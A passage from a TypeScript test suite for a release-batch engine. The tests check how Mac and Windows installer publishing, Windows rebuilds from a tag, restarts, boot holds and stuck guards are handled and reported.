    const w = world({ children: [meta('m'), meta('a', { masterId: 'm', createdAt: 2 }), meta('n'), meta('c', { masterId: 'n', createdAt: 3 })] })
    w.set('n', { isMaster: true })
    w.registry.hasCompletedTurn = () => true
    let releases = 0
    w.setOutcome((o) =>
      o.step === 'release' && ++releases === 2
        ? { log: `pushed master at ${o.expect ?? 'c0ffee0000000000000000000000000000000000'} and release-278 to origin\nreleased v278 (tag release-278, package.json 1.0.278) — publish it with: bun run release:publish` }
        : {}
    )
    w.publish.waitFor('MacBook Pro', 'it is not linked')
    const b = w.make({ ...quick, releaseState: feed.releaseState })
    for (const [m, child] of [['m', 'a'], ['n', 'c']]) {
      b.setRules(m, { steps: [S.land, S.gate, S.release, S.publish] })
      b.landed(w.landed(child))
    }
    const first = b.review('m')
    await until(() => steps(b.get('m')).publish[1] === 'waiting for MacBook Pro: it is not linked')
    const second = b.review('n')
    await first
    expect(steps(b.get('m')).publish).toEqual(['skipped', 'not published: v1.0.278, a later release, is in line to publish and holds everything v1.0.277 has'])
    await until(() => steps(b.get('n')).publish[1] === 'waiting for MacBook Pro: it is not linked')
    w.publish.macBack()
    await until(() => w.publish.calls.length === 1)
    expect(w.publish.calls[0].args.version).toBe('1.0.278')
    feed.live('1.0.278')
    w.publish.line('phase ✓ total 4m12s 1.0.278')
    w.publish.line('phase ✓ windows 4m02s')
    await second
    await until(() => steps(b.get('n')).publish[0] !== 'running')
    expect(steps(b.get('n')).publish[0]).toBe('passed')
  })

  it('builds the Windows half here from the tag when the Mac half is live without it, and reports each half apart', async () => {
    const feed = fakeFeed()
    feed.live('1.0.277', 'absent')
    const builds: { cwd: string; version: string; sha: string }[] = []
    const windowsHalf = {
      build: (job: { cwd: string; version: string; sha: string }, onLine: (line: string) => void) => {
        builds.push(job)
        onLine('phase ✓ windows 3m02s')
        return { done: Promise.resolve({ ok: true, text: 'done' }), stop: () => {} }
      }
    }
    const { w, b, review } = ending({ releaseState: feed.releaseState, windowsHalf, winGraceMs: 0 })
    await review()
    await until(() => w.reports.some((r) => r.text.includes('Windows files were missing')))
    expect(builds).toEqual([{ cwd: expect.any(String), version: '1.0.277', sha: 'c0ffee0000000000000000000000000000000000' }])
    expect(steps(b.get('m')).publish[1]).toMatch(/^v1\.0\.277 is live for the Mac; Windows files added from this host in \d+s$/)
    expect(w.reports.some((r) => r.text.includes('This host built them from the tag and added them'))).toBe(true)
    // Both halves were there before the batch said done: the build's report comes before the batch's own.
    expect(w.reports.findIndex((r) => r.text.includes('This host built them'))).toBeLessThan(w.reports.findIndex((r) => r.text.includes('The batch is done')))

    // Its build failing: the Mac's release stays live, and the master is told how to add them by hand.
    const failing = { build: () => ({ done: Promise.resolve({ ok: false, text: 'the upload of temp-code-1.0.277-setup.exe failed 6 times: GitHub answered 503' }), stop: () => {} }) }
    const e2 = ending({ releaseState: feed.releaseState, windowsHalf: failing, winGraceMs: 0 })
    await e2.review()
    await until(() => e2.w.reports.some((r) => r.text.includes('NOT on the release')))
    expect(steps(e2.b.get('m')).publish).toEqual(['passed', 'v1.0.277 is live for the Mac; Windows files NOT on it'])
    const told = e2.w.reports.find((r) => r.text.includes('NOT on the release'))!.text
    expect(told).toContain("this host's build from the tag failed")
    expect(told).toContain('scripts/release-publish-win.sh in a clean tree at the tag v1.0.277')
  })

  it("Windows files that do not match each other are never called live: this host replaces them at once and says so", async () => {
    // v1.0.567: the box's installer beside the Mac's latest.yml, the Mac half live. By size alone it can look live.
    const why = 'temp-code-1.0.277-setup.exe is 241935420 bytes and latest.yml says 241931713'
    const feed = fakeFeed()
    feed.live('1.0.277', 'live')
    let mended = false
    const releaseState = async (version: string, verify?: boolean): Promise<ReleaseState> => ({ ...(await feed.releaseState(version)), ...(verify && !mended ? { windows: 'broken' as const, windowsWhy: why } : {}) })
    let said = ''
    const windowsHalf = { build: () => ((said = steps(e.b.get('m')).publish[1]), (mended = true), { done: Promise.resolve({ ok: true, text: 'done' }), stop: () => {} }) }
    const e = ending({ releaseState, windowsHalf, winGraceMs: 600_000 })
    await e.review()
    expect(said).toBe('v1.0.277 is live for the Mac; its Windows files do not match and are being replaced')
    expect(steps(e.b.get('m')).publish[1]).toMatch(/^v1\.0\.277 is live for the Mac; Windows files replaced from this host in \d+s$/)
    expect(e.w.reports.some((r) => r.text.includes(`did not match each other (${why}). This host built them from the tag and replaced all four`))).toBe(true)

    // The repair failing: what is wrong is said, not "NOT on it".
    mended = false
    const failing = { build: () => ({ done: Promise.resolve({ ok: false, text: 'GitHub answered 503' }), stop: () => {} }) }
    const f = ending({ releaseState, windowsHalf: failing, winGraceMs: 600_000 })
    await f.review()
    expect(steps(f.b.get('m')).publish).toEqual(['passed', 'v1.0.277 is live for the Mac; Windows files on it do NOT match'])
    expect(f.w.reports.some((r) => r.text.includes(`do NOT match each other (${why}), so no Windows PC can update to it`))).toBe(true)
  })

  it("says the Windows files are live, not added here, when this host waited for the pass that owned them", async () => {
    const feed = fakeFeed()
    feed.live('1.0.277', 'absent')
    const windowsHalf = { build: () => ({ done: Promise.resolve({ ok: true, text: 'v1.0.277 already has its Windows files', others: true as const }), stop: () => {} }) }
    const { w, b, review } = ending({ releaseState: feed.releaseState, windowsHalf, winGraceMs: 0 })
    await review()
    expect(steps(b.get('m')).publish).toEqual(['passed', 'v1.0.277 is live for the Mac; Windows files live'])
    expect(w.reports.some((r) => r.text.includes('This host built them'))).toBe(false)
  })

  it("a Mac with no cargo-xwin leaves the Windows files to this host: built at once from the tag, and the step says done only with both halves", async () => {
    const feed = fakeFeed()
    const builds: string[] = []
    let built!: (out: { ok: boolean; text: string }) => void
    const windowsHalf = {
      build: (job: { version: string }) => {
        builds.push(job.version)
        return { done: new Promise<{ ok: boolean; text: string }>((resolve) => (built = resolve)), stop: () => {} }
      }
    }
    const w = world()
    // The Mac's own pass would get twelve minutes of grace: its line ends the wait at once.
    const b = w.make({ ...quick, releaseState: feed.releaseState, windowsHalf })
    b.setRules('m', { steps: [S.land, S.gate, S.release, S.publish, S.deploy] })
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    const run = b.review('m')
    await until(() => w.publish.calls.length === 1)
    feed.live('1.0.277', 'absent')
    w.publish.line('phase ✓ total 4m12s 1.0.277')
    w.publish.line('phase – windows left to the box: no cargo-xwin on this Mac')
    // The Mac's run goes on (its proofs): the build here does not wait for it.
    await until(() => builds.length === 1)
    expect(b.get('m').steps[3].log).toContain("== v1.0.277: Mac half live, Windows half not there (the Mac's pass: left to this host, it has no cargo-xwin). Building it here from the tag")
    expect(w.announced).toEqual(['1.0.277'])
    // Not done yet: the step runs, and the deploy after it has not started (it would restart this host under the build).
    expect(steps(b.get('m')).publish).toEqual(['running', 'v1.0.277 is live for the Mac; its Windows files next'])
    expect(steps(b.get('m')).deploy[0]).toBe('pending')
    expect(w.deploy.requested).toEqual([])
    feed.set({ windows: 'live' })
    built({ ok: true, text: 'done' })
    await until(() => steps(b.get('m')).publish[0] === 'passed')
    expect(steps(b.get('m')).publish[1]).toMatch(/^v1\.0\.277 published in \d+s; Windows files added from this host in \d+s$/)
    await until(() => w.deploy.requested.length === 1)
    expect(w.deploy.requested).toEqual(['v1.0.277'])
    w.publish.finish({ ok: true, exit: 0, version: '1.0.277', text: 'Published 1.0.277' })
    await run.catch(() => undefined)
  })

  it("the next version's publish does not wait for this one's Windows files: the line is free once the Mac half is live", async () => {
    const feed = fakeFeed()
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm', createdAt: 2 }), meta('n'), meta('c', { masterId: 'n', createdAt: 3 })] })
    w.set('n', { isMaster: true })
    w.registry.hasCompletedTurn = () => true
    let releases = 0
    w.setOutcome((o) =>
      o.step === 'release' && ++releases === 2
        ? { log: `pushed master at ${o.expect ?? 'c0ffee0000000000000000000000000000000000'} and release-278 to origin\nreleased v278 (tag release-278, package.json 1.0.278) — publish it with: bun run release:publish` }
        : {}
    )
    // The box's build of v277's Windows files never ends in this test.
    const windowsHalf = { build: () => ({ done: new Promise<{ ok: boolean; text: string }>(() => {}), stop: () => {} }) }
    const b = w.make({ ...quick, releaseState: feed.releaseState, windowsHalf })
    for (const [m, child] of [['m', 'a'], ['n', 'c']]) {
      b.setRules(m, { steps: [S.land, S.gate, S.release, S.publish] })
      b.landed(w.landed(child))
    }
    void b.review('m')
    await until(() => w.publish.calls.length === 1)
    void b.review('n')
    await until(() => steps(b.get('n')).publish[1] === 'after the publish of v1.0.277')
    feed.live('1.0.277', 'absent')
    w.publish.line('phase ✓ total 4m12s 1.0.277')
    w.publish.line('phase – windows left to the box: no cargo-xwin on this Mac')
    // v277's step still waits for its Windows files; v278 is asked of the Mac all the same.
    await until(() => w.publish.calls.length === 2)
    expect(w.publish.calls[1].args.version).toBe('1.0.278')
    expect(steps(b.get('m')).publish).toEqual(['running', 'v1.0.277 is live for the Mac; its Windows files next'])
    b.dispose()
  })

  it('a publish asked for without the Windows files (--no-win) owes none: nothing is built, and the step passes on the Mac half', async () => {
    const feed = fakeFeed()
    const builds: string[] = []
    const windowsHalf = { build: (job: { version: string }) => (builds.push(job.version), { done: Promise.resolve({ ok: true, text: 'done' }), stop: () => {} }) }
    const { w, b, review } = ending({ releaseState: feed.releaseState, windowsHalf })
    const run = review()
    await until(() => w.publish.calls.length === 1)
    feed.live('1.0.277', 'absent')
    w.publish.line('phase ✓ total 4m12s 1.0.277')
    w.publish.line('phase – windows skipped (--no-win)')
    await run
    expect(builds).toEqual([])
    expect(steps(b.get('m')).publish).toEqual(['passed', expect.stringMatching(/^v1\.0\.277 published in \d+s$/)])
  })

  it('Stop during the wait for the Windows files ends the wait, not the release: the step passes on the Mac half and says so', async () => {
    const feed = fakeFeed()
    const windowsHalf = { build: () => ({ done: new Promise<{ ok: boolean; text: string }>(() => {}), stop: () => {} }) }
    const { w, b, review } = ending({ releaseState: feed.releaseState, windowsHalf })
    const run = review()
    await until(() => w.publish.calls.length === 1)
    feed.live('1.0.277', 'absent')
    w.publish.line('phase ✓ total 4m12s 1.0.277')
    w.publish.line('phase – windows left to the box: no cargo-xwin on this Mac')
    await until(() => b.get('m').steps[3].log.some((l) => l.includes('Building it here from the tag')))
    expect(await b.stopStep('m', 'publish')).toEqual({ stopped: true })
    await run
    expect(steps(b.get('m')).publish).toEqual(['passed', expect.stringMatching(/^v1\.0\.277 published in \d+s; its Windows files were not waited for$/)])
    expect(w.reports.filter((r) => r.status === 'failed')).toEqual([])
  })

  it("a Mac that answers 'no signing identity' is not asked twice: the step chooses again and waits for one that can, and fails nothing", async () => {
    const feed = fakeFeed()
    const { w, b, review } = ending({ releaseState: feed.releaseState })
    const run = review()
    await until(() => w.publish.calls.length === 1)
    // The box has struck that Mac from the choice (peerPublish.ts): the next look finds none that can.
    w.publish.waitFor('a Mac that can publish', 'Mac mini has no signing identity')
    w.publish.fail(new MacCannotSign('env_mac', 'On Mac mini, the Keychain holds no Developer ID Application identity (security find-identity -v -p codesigning): this Mac cannot sign a release.'))
    await until(() => steps(b.get('m')).publish[1] === 'waiting for a Mac that can publish: Mac mini has no signing identity')
    expect(b.get('m').steps[3].log.some((l) => l.includes('the Keychain holds no Developer ID Application identity') && l.endsWith('It is not asked again until its Keychain says otherwise'))).toBe(true)
    expect(w.reports.filter((r) => r.status === 'failed')).toEqual([])
    // Its certificate arrives and it registers again: asked, and the release goes out.
    w.publish.macBack()
    await until(() => w.publish.calls.length === 2)
    feed.live('1.0.277')
    w.publish.line('phase ✓ total 4m12s 1.0.277')
    w.publish.line('phase ✓ windows 4m02s')
    await run
    expect(steps(b.get('m')).publish[0]).toBe('passed')

    // A Mac the step held to (it was busy with an earlier version) and that then has no identity is let go: the
    // step waits for one that can, rather than ask the same Mac again and fail.
    const held = ending({ releaseState: fakeFeed().releaseState })
    const run3 = held.review()
    await until(() => held.w.publish.calls.length === 1)
    held.w.publish.finish({ ok: false, exit: 1, version: '1.0.277', text: 'a publish of v1.0.276 is already running' })
    await until(() => held.w.publish.calls.length === 2)
    held.w.publish.waitFor('a Mac that can publish', 'Mac mini has no signing identity')
    held.w.publish.fail(new MacCannotSign('env_mac', 'On Mac mini, the Keychain holds no Developer ID Application identity'))
    await until(() => steps(held.b.get('m')).publish[1] === 'waiting for a Mac that can publish: Mac mini has no signing identity')
    expect(held.w.publish.calls).toHaveLength(2)
    expect(held.w.reports.filter((r) => r.status === 'failed')).toEqual([])
    expect(await held.b.stopStep('m', 'publish')).toEqual({ stopped: true })
    await run3

    // The same Mac saying so twice in one run is a failure, said once, not a loop.
    const again = ending({ releaseState: fakeFeed().releaseState })
    const run2 = again.review()
    await until(() => again.w.publish.calls.length === 1)
    again.w.publish.fail(new MacCannotSign('env_mac', 'On Mac mini, the Keychain holds no Developer ID Application identity'))
    await until(() => again.w.publish.calls.length === 2)
    again.w.publish.fail(new MacCannotSign('env_mac', 'On Mac mini, the Keychain holds no Developer ID Application identity'))
    await run2
    expect(again.w.publish.calls).toHaveLength(2)
    expect(steps(again.b.get('m')).publish[0]).toBe('failed')
  })

  it('a restart during the wait for the Windows files: the step found running reads the feed, keeps the count of builds, builds once more and passes', async () => {
    const feed = fakeFeed()
    feed.live('1.0.9', 'absent')
    const w = world()
    w.store.setSetting(
      'batch:m',
      JSON.stringify({
        masterId: 'm',
        rules: { land: 'as-they-finish', steps: [S.land, S.gate, S.release, S.publish], then: 'notify' },
        version: '1.0.9',
        released: 'c0ffee0000000000000000000000000000000000',
        winOwed: { version: '1.0.9', sha: 'c0ffee0000000000000000000000000000000000', since: 1, tries: 1 },
        steps: [{ id: 'publish', status: 'running', detail: 'v1.0.9 is live for the Mac; its Windows files next', at: 1, log: [] }],
        landed: ['a']
      })
    )
    const builds: string[] = []
    const windowsHalf = { build: (job: { version: string }) => (builds.push(job.version), feed.set({ windows: 'live' }), { done: Promise.resolve({ ok: true, text: 'done' }), stop: () => {} }) }
    const b = w.make({ ...quick, releaseState: feed.releaseState, windowsHalf, winGraceMs: 0 })
    await b.resumeAfterBoot()
    await until(() => steps(b.get('m')).publish[0] !== 'running')
    // One look, one build: the boot does not start a second beside the step's own.
    expect(builds).toEqual(['1.0.9'])
    expect(steps(b.get('m')).publish[1]).toMatch(/^v1\.0\.9 is live for the Mac; Windows files added from this host in \d+s$/)
    expect(w.reports.some((r) => r.text.includes("The batch's publish of v1.0.9 went out: this host restarted while it ran"))).toBe(true)
  })
})

describe("Batches: the end's guard after a restart (the fault of release 547)", () => {
  const quick = { publishPollMs: 5, feedRereadMs: 1 }
  const DEPLOY_FIRST = [S.land, S.gate, S.release, S.deploy, S.publish]

  /** An end that ran its gate and release and asked for the deploy, then the host restarted under it: the new
   *  process over the same store, with the box's update still in its last seconds. */
  const restartedInDeploy = async (boot: 'held' | 'plain') => {
    const w = world()
    const feed = fakeFeed()
    const b = w.make({ ...quick, releaseState: feed.releaseState })
    b.setRules('m', { steps: DEPLOY_FIRST })
    w.set('b', { status: 'idle' })
    b.landed(w.landed('a'))
    const first = b.review('m')
    await until(() => steps(b.get('m')).deploy[0] === 'running')
    b.dispose()
    await first
    w.deploy.set({ phase: 'running' })
    const b2 = w.make({ ...quick, releaseState: feed.releaseState })
    if (boot === 'held') b2.holdForBoot()
    return { w, feed, b2 }
  }

  // The fault's own sequence, as the live batch ran it. Without boot's hold (take `gating.all = true` out of
  // `holdForBoot`) the deploy is asked for twice, which is the assertion that fails. On release 547's engine the
  // second follower's hold then leaked, and the last line answered "The batch's own steps are running, nothing new
  // started: starting." with no step running; the one-follower rule (next test) now lets that hold go.
  it("the fault's sequence, with boot's hold: a review in the new process before boot looked at the rows starts nothing, the deploy is asked for once, the publish fails, the rules are set, the master lands, and batch_gate starts", async () => {
    const { w, b2 } = await restartedInDeploy('held')
    // A thread settles while the host still resumes its threads: the batch is reviewed before boot's own look.
    await b2.review('m')
    await flush()
    await b2.resumeAfterBoot()
    await flush()
    // The deploy was asked for once, by the old process: the new one follows it.
    expect(w.deploy.requested).toEqual(['master'])
    expect(b2.get('m').steps[0].log).not.toContain("== the master is back: the end's steps run on from where they stood")
    w.deploy.exit(0)
    await until(() => w.publish.calls.length === 1)
    w.publish.finish({ ok: false, exit: 1, version: '1.0.277', text: 'working tree is dirty' })
    await until(() => steps(b2.get('m')).publish[0] === 'failed')
    await flush()
    // A thread is at work again (so no end starts by itself), the master sets the rules and lands a branch itself.
    w.set('b', { status: 'running' })
    b2.setRules('m', { steps: DEPLOY_FIRST }, 'thread')
    b2.landed({ session: w.sessions.get('m')!, branch: 'r9-speed-boot', target: 'master', sha: 'abc', subjects: ['boot slice'] })
    await flush()
    expect(await b2.gate(w.sessions.get('m')!, { release: true })).toMatch(/^Started: Gate/)
  })

  const STUCK = "== the end's guard was held with no step running and nothing queued: let go, so the batch goes on"
  const BACK = "== the master is back: the end's steps run on from where they stood"
  /** the engine's guard, for a hold nothing owns: what the fault left behind */
  const guard = (b: Batches) => (b as unknown as { gating: { add(id: string): void; own(id: string): boolean } }).gating
  const master = (w: ReturnType<typeof world>) => w.sessions.get('m')!
  const ownLanding = (w: ReturnType<typeof world>): Landed => ({ session: master(w), branch: 'by-the-master', target: 'master', sha: 'abc', subjects: ['m: landed it itself'] })

  // The same sequence with no hold (the repro of release 547 on an engine nobody told it is booting): the deploy is
  // followed twice, and the guard must still come free.
  it('a deploy followed twice keeps one follower and one hold: the one cut is closed, and the guard is let go when the end stops (rule a)', async () => {
    // No boot hold (an engine nobody told it is booting): the review before boot's look still takes the saved run.
    const { w, b2 } = await restartedInDeploy('plain')
    await b2.review('m')
    await flush()
    expect(b2.get('m').steps[0].log).toContain(BACK)
    await b2.resumeAfterBoot()
    await flush()
    w.deploy.exit(0)
    await until(() => w.publish.calls.length === 1)
    // One follower closed the step, once: the publish was asked for once.
    await flush()
    expect(w.publish.calls.length).toBe(1)
    w.publish.finish({ ok: false, exit: 1, version: '1.0.277', text: 'working tree is dirty' })
    await until(() => steps(b2.get('m')).publish[0] === 'failed')
    await flush()
    expect(guard(b2).own('m')).toBe(false)
    // Let go by the follower itself, not found stuck afterwards.
    expect(b2.get('m').steps[0].log).not.toContain(STUCK)
  })

  it('a guard held by nothing is let go at the next review, and the land step says why; one a run holds is left alone (rule a)', async () => {
    const w = world()
    const b = w.make()
    b.setRules('m', { steps: [S.land, S.gate, S.release] })
    b.landed(w.landed('a'))
    await flush()
    // A hold nothing owns: no run in flight, no deploy followed, no step running.
    guard(b).add('m')
    expect(guard(b).own('m')).toBe(true)
    await b.review('m')
    expect(guard(b).own('m')).toBe(false)
    expect(b.get('m').steps[0].log).toContain(STUCK)
    // And the batch goes on: every thread done, its end runs.
    w.set('b', { status: 'idle' })
    await b.review('m')
    expect(steps(b.get('m')).release[0]).toBe('passed')

    // A gate that runs holds the guard for a reason: reviews while it runs let nothing go.
    const w2 = world()
    let pass = (): void => {}
    const held = new Promise<void>((r) => (pass = r))
    const b2 = w2.make({ runGate: async (o) => (await held, w2.runGate(o)) })
    b2.setRules('m', { steps: [S.land, S.gate, S.release] })
    w2.set('b', { status: 'idle' })
    b2.landed(w2.landed('a'))
    await until(() => steps(b2.get('m')).gate[0] === 'running')
    await b2.review('m')
    expect(guard(b2).own('m')).toBe(true)
    expect(await b2.gate(master(w2))).toMatch(/^The batch's own steps are running, nothing new started: Gate/)
    pass()
    await until(() => steps(b2.get('m')).release[0] === 'passed')
    await flush()
    expect(b2.get('m').steps[0].log).not.toContain(STUCK)

    // So does a run with no step running yet: batch_gate still reading the checkout's branch.
    const w3 = world()
    let read = (): void => {}
    const reading = new Promise<void>((r) => (read = r))
    const b3 = w3.make({ branchOf: async () => (await reading, 'master') })
    b3.setRules('m', { steps: [S.land, S.gate, S.release] })
    b3.landed(w3.landed('a'))
    await flush()
    const call = b3.gate(master(w3))
    await flush()
    expect(guard(b3).own('m')).toBe(true)
    expect(b3.get('m').steps.some((x) => x.kind !== 'land' && x.status === 'running')).toBe(false)
    await b3.review('m')
    expect(await b3.gate(master(w3))).toBe("The batch's own steps are running, nothing new started: starting.")
    expect(guard(b3).own('m')).toBe(true)
    read()
    expect(await call).toMatch(/^Started: Gate/)
    await until(() => steps(b3.get('m')).release[0] === 'passed')
    expect(b3.get('m').steps[0].log).not.toContain(STUCK)
  })

  it('batch_gate on a guard held by nothing lets it go and starts, instead of answering "starting" (rule d)', async () => {
    const w = world()
    const b = w.make()
    b.setRules('m', { steps: [S.land, S.gate, S.release] })
    b.landed(w.landed('a'))
    await flush()
    guard(b).add('m')
    expect(await b.gate(master(w))).toMatch(/^Started: Gate/)
    expect(b.get('m').steps[0].log).toContain(STUCK)
    await until(() => steps(b.get('m')).release[0] === 'passed')

    // Let go by a call that then refuses: the batch is looked at again all the same, and the end that was due runs.
    const w2 = world()
    const b2 = w2.make()
    b2.setRules('m', { steps: [S.land, S.gate] })
    await flush()
    // Every thread done with no review of it (nothing follows the registry here), and the guard held by nothing.
    w2.set('b', { status: 'idle' })
    guard(b2).add('m')
    expect(await b2.gate(master(w2))).toBe('refused: nothing has landed yet; children land through merge_branch first')
    await until(() => b2.get('m').finishedAt !== null)
  })

  it('while boot holds every batch, batch_gate says the host has just started and a review starts nothing; after boot the review that came runs (rule d)', async () => {
    const w = world()
    const b = w.make()
    b.holdForBoot()
    b.landed(w.landed('a'))
    w.set('b', { status: 'idle' })
    await b.review('m')
    await flush()
    expect(await b.gate(master(w))).toBe('refused: this host has just started and is still reading its batches; call again in a moment')
    expect(w.runs).toEqual([])
    // Held, the batch is not open by that hold alone.
    expect(guard(b).own('m')).toBe(false)
    await b.resumeAfterBoot()
    await until(() => steps(b.get('m')).release[0] === 'passed')
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
  })

  it('a review under boot\'s hold reads, writes and tells nothing: a saved outage and a failed thread are boot\'s to read first', async () => {
    const w = world()
    w.set('a', { status: 'error' })
    const saved = JSON.stringify({
      masterId: 'm',
      rules: { land: 'as-they-finish', steps: [S.land, S.gate, S.release], then: 'notify' },
      armed: true,
      ranChildren: null,
      blocked: { sessionId: 'env_far:x1', why: 'unreachable', environmentId: 'env_far' },
      steps: [],
      landed: []
    })
    w.store.setSetting('batch:m', saved)
    const b = w.make()
    b.holdForBoot()
    await b.review('m')
    await flush()
    expect(w.store.getSetting('batch:m')).toBe(saved)
    expect(w.reports).toEqual([])
    // After the look the review that came runs, and says what blocks the batch.
    await b.resumeAfterBoot()
    await until(() => w.reports.length > 0)
    expect(w.reports.at(-1)?.status).toBe('blocked')
  })

  it("a landing's own commands wait under boot's hold, owed on the row, and run after the look", async () => {
    const w = world()
    const b = w.make({ shell: sh })
    b.setRules('m', { steps: [S.land, shell('check', 'true', { when: 'each-landing' })] })
    b.holdForBoot()
    b.landed(w.landed('a'))
    await new Promise((r) => setTimeout(r, 30))
    expect(steps(b.get('m')).check[0]).toBe('pending')
    expect(JSON.parse(w.store.getSetting('batch:m')!).landingDebts).toHaveLength(1)
    await b.resumeAfterBoot()
    await until(() => steps(b.get('m')).check[0] === 'passed')
  })

  it("a landing under boot's hold on a finished batch reopens its end steps at the look: the new cycle's deploy does not take the last cycle's publish for its own", async () => {
    const w = world()
    w.store.setSetting(
      'batch:m',
      JSON.stringify({
        masterId: 'm',
        rules: { land: 'as-they-finish', steps: DEPLOY_FIRST, then: 'notify' },
        version: '1.0.9',
        released: 'c0ffee0000000000000000000000000000000000',
        armed: false,
        finishedAt: 5,
        ranChildren: ['b', 'a'],
        steps: [
          { id: 'land', status: 'passed', detail: '1 of 2 landed', at: 1, log: [] },
          { id: 'gate', status: 'passed', detail: 'passed', at: 1, log: [] },
          { id: 'release', status: 'passed', detail: 'release-9 tagged', at: 1, log: [] },
          { id: 'deploy', status: 'passed', detail: 'v1.0.9 deployed', at: 1, log: [] },
          { id: 'publish', status: 'passed', detail: 'v1.0.9 published', at: 1, log: [] }
        ],
        landed: ['a']
      })
    )
    w.set('b', { status: 'idle' })
    const b = w.make({ ...quick, releaseState: fakeFeed().releaseState })
    b.holdForBoot()
    b.landed(w.landed('b'))
    // Nothing reset under the hold.
    expect(steps(b.get('m')).publish[0]).toBe('passed')
    await b.resumeAfterBoot()
    expect(steps(b.get('m')).publish[0]).toBe('pending')
    expect(b.get('m').finishedAt).toBeNull()
    await until(() => w.deploy.requested.length === 1)
    // The branch, not the tag of a publish this cycle has not made.
    expect(w.deploy.requested).toEqual(['master'])
    b.dispose()
  })

  it("a landing under boot's hold on a batch whose publish was lost opens a new cycle at the look, as one right after boot does", async () => {
    const w = world()
    w.store.setSetting(
      'batch:m',
      JSON.stringify({
        masterId: 'm',
        rules: { land: 'as-they-finish', steps: [S.land, S.gate, S.release, S.publish], then: 'notify' },
        version: '1.0.9',
        released: 'c0ffee0000000000000000000000000000000000',
        armed: false,
        ranChildren: ['b', 'a'],
        phase: { at: 'steps', run: 'r1', next: 3, said: {}, gated: true },
        steps: [
          { id: 'gate', status: 'passed', detail: 'passed', at: 1, log: [] },
          { id: 'release', status: 'passed', detail: 'release-9 tagged', at: 1, log: [] },
          { id: 'publish', status: 'running', detail: 'v1.0.9 on the Mac', at: 1, log: [] }
        ],
        landed: ['a']
      })
    )
    w.set('b', { status: 'idle' })
    const b = w.make({ publishPollMs: 5, feedRereadMs: 60_000, releaseState: fakeFeed({ feed: '1.0.8' }).releaseState })
    b.holdForBoot()
    b.landed(w.landed('b'))
    await flush()
    await b.resumeAfterBoot()
    // Reopened before boot read it: the cut publish is no step to call lost or to follow on the feed.
    expect(steps(b.get('m')).publish[0]).toBe('pending')
    // The end runs again from its gate, on the head that has the landing.
    await until(() => w.runs.some((r) => r.step === 'gate'))
    await until(() => w.publish.calls.length === 1)
    expect(steps(b.get('m')).publish).toEqual(['running', 'v1.0.277 on the Mac'])
    expect(w.reports.some((r) => /restarted/.test(r.text))).toBe(false)
    b.dispose()
  })

  it("a landing under boot's hold on a batch whose publish waited for its Mac: the wait is not resumed, the step is not left running, and the new cycle runs", async () => {
    const w = world()
    w.set('b', { status: 'running' })
    const b = w.make({ publishPollMs: 5, feedRereadMs: 60_000, releaseState: fakeFeed({ feed: '1.0.8' }).releaseState })
    b.holdForBoot()
    // Set as the engine holds it in memory: a row read from the store keeps no wait (`parseRow`).
    const waiting = freshRow('m', { land: 'as-they-finish', steps: [S.land, S.gate, S.release, S.publish], then: 'notify' })
    Object.assign(waiting, {
      version: '1.0.9',
      released: 'c0ffee0000000000000000000000000000000000',
      armed: false,
      ranChildren: ['b', 'a'],
      landed: ['a'],
      publishWait: { version: '1.0.9', mac: 'MacBook Pro', since: 1 },
      publishAsked: 1,
      phase: { at: 'steps', run: 'r1', next: 3, said: {}, gated: true }
    })
    for (const step of waiting.steps) {
      if (step.id === 'gate' || step.id === 'release') Object.assign(step, { status: 'passed', detail: 'passed', at: 1 })
      if (step.id === 'publish') Object.assign(step, { status: 'running', detail: 'waiting for MacBook Pro', at: 1, startedAt: 1 })
    }
    b.seedRow(waiting)
    b.landed(w.landed('b'))
    await flush()
    await b.resumeAfterBoot()
    await flush()
    // Nothing of the old cycle's publish is kept.
    expect(waiting.publishWait).toBeUndefined()
    expect(waiting.publishAsked).toBeUndefined()
    // A thread still out: no cycle yet, and nothing of the old one is left running.
    expect(steps(b.get('m')).publish[0]).toBe('pending')
    expect(guard(b).own('m')).toBe(false)
    expect(w.publish.calls).toEqual([])
    w.set('b', { status: 'idle' })
    void b.review('m')
    await until(() => w.publish.calls.length === 1)
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    b.dispose()
  })

  it("the feed's watch of a publish the restart cut ends when a later cycle begins the step again: it writes nothing on the live publish", async () => {
    const w = world()
    w.store.setSetting(
      'batch:m',
      JSON.stringify({
        masterId: 'm',
        rules: { land: 'as-they-finish', steps: [S.land, S.gate, S.release, S.publish], then: 'notify' },
        version: '1.0.9',
        released: 'c0ffee0000000000000000000000000000000000',
        armed: false,
        ranChildren: ['b', 'a'],
        phase: { at: 'steps', run: 'r1', next: 3, said: {}, gated: true },
        steps: [
          { id: 'gate', status: 'passed', detail: 'passed', at: 1, log: [] },
          { id: 'release', status: 'passed', detail: 'release-9 tagged', at: 1, log: [] },
          { id: 'publish', status: 'running', detail: 'v1.0.9 on the Mac', at: 1, log: [] }
        ],
        landed: ['a']
      })
    )
    w.set('b', { status: 'idle' })
    const b = w.make({ publishPollMs: 5, feedRereadMs: 15, releaseState: fakeFeed({ feed: '1.0.8' }).releaseState })
    b.holdForBoot()
    await b.resumeAfterBoot()
    await until(() => /reading the feed each minute/.test(steps(b.get('m')).publish[1] as string))
    // A landing after boot: the end runs again, and its own publish is asked of the Mac.
    b.landed(w.landed('b'))
    await until(() => w.publish.calls.length === 1)
    expect(steps(b.get('m')).publish).toEqual(['running', 'v1.0.277 on the Mac'])
    // Several reads of the feed later, the old watch has touched nothing.
    await new Promise((r) => setTimeout(r, 80))
    expect(steps(b.get('m')).publish).toEqual(['running', 'v1.0.277 on the Mac'])
    expect(w.reports.some((r) => /restarted/.test(r.text))).toBe(false)
    b.dispose()
  })

  /** a batch whose publish of 1.0.9 was running when the host went down, as boot finds it */
  const cutPublish = (w: ReturnType<typeof world>): void =>
    w.store.setSetting(
      'batch:m',
      JSON.stringify({
        masterId: 'm',
        rules: { land: 'as-they-finish', steps: [S.land, S.gate, S.release, S.publish], then: 'notify' },
        version: '1.0.9',
        released: 'c0ffee0000000000000000000000000000000000',
        armed: false,
        ranChildren: ['b', 'a'],
        phase: { at: 'steps', run: 'r1', next: 3, said: {}, gated: true },
        steps: [
          { id: 'gate', status: 'passed', detail: 'passed', at: 1, log: [] },
          { id: 'release', status: 'passed', detail: 'release-9 tagged', at: 1, log: [] },
          { id: 'publish', status: 'running', detail: 'v1.0.9 on the Mac', at: 1, log: [] }
        ],
